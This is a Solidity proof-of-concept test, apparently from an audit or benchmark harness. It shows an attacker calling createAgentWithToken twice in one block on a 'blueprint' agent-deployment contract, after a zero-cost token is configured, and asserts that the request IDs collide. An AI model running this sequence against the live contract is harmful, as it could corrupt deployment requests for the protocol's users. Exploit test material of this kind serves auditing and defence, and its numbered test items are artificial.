// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L08_r1 is ExhibitHarness {
    function _setupZeroCostToken() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupZeroCostToken();

        bytes32 pid = keccak256("same-block-agent-project");
        string memory proposal = "base64-proposal";
        string memory serverURL = "app.crestal.network";

        vm.startPrank(attacker);

        bytes32 req1 = blueprint.createAgentWithToken(
            pid, proposal, address(0), serverURL, address(mockToken)
        );

        (bool ok2, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                proposal,
                address(0),
                serverURL,
                address(mockToken)
            )
        );

        vm.stopPrank();

        assertTrue(ok2, "second same-block createAgentWithToken reverted");
        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req1, req2, "requestIDs did not collide");

        (uint8 status,) = blueprint.requestDeploymentStatus(req1);
        assertEq(status, uint8(1), "deployment status not Issued");
    }
}
